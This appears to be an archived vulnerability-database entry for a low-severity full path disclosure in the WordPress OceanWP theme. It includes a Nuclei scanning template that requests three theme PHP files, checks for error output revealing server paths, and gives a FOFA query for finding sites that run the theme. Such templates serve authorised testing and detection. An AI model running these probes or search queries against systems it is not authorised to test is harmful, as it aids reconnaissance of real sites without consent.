---
title: 'wp-oceanwp-fpd: WordPress OceanWP - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress OceanWP
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-oceanwp-fpd.yaml
biupoc_url: https://poc.biu.life/ti/isz1iCE6o2OaBUEmQ5XX6fBXxk_EALrspGmzZIXTO_2qBCvpyxen3hqnoTXUhsplYSe2b3869sTGBtc63uZQeqcQEW4IJjoxXDgN25fO
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-oceanwp-full-path-disclosure_28357
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-oceanwp-fpd.yaml
- https://s4e.io/tools/wordpress-oceanwp-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-oceanwp-fpd: WordPress OceanWP - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/isz1iCE6o2OaBUEmQ5XX6fBXxk_EALrspGmzZIXTO_2qBCvpyxen3hqnoTXUhsplYSe2b3869sTGBtc63uZQeqcQEW4IJjoxXDgN25fO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress OceanWP
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress OceanWP theme is vulnerable to full path disclosure via direct access to theme files.

## PoC

```yaml
id: wp-oceanwp-fpd

info:
  name: WordPress OceanWP - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress OceanWP theme is vulnerable to full path disclosure via direct access to theme files.
  reference:
    - https://wordpress.org/themes/oceanwp/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: oceanwp
    framework: wordpress
    fofa-query: body="/wp-content/themes/oceanwp/"
  tags: wp,wordpress,wp-theme,fpd,oceanwp,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/oceanwp/inc/helpers.php"
      - "{{BaseURL}}/wp-content/themes/oceanwp/inc/customizer/customizer.php"
      - "{{BaseURL}}/wp-content/themes/oceanwp/inc/walker/menu-walker.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "/themes/oceanwp", "Uncaught Error:")'
        condition: and
# digest: 4a0a00473045022100df9bc00745ce610f2e899d29957e288564d392efcf7b4802cdfea07c6afad4c802204159fcdc28d1a42993b4ddac77977df642c74724415e890207fd302d10b7c354:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-oceanwp-fpd-wordpress-oceanwp-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-oceanwp-fpd-wordpress-oceanwp-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-oceanwp-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-oceanwp-full-path-disclosure_28357
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-oceanwp-fpd.yaml
- https://s4e.io/tools/wordpress-oceanwp-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
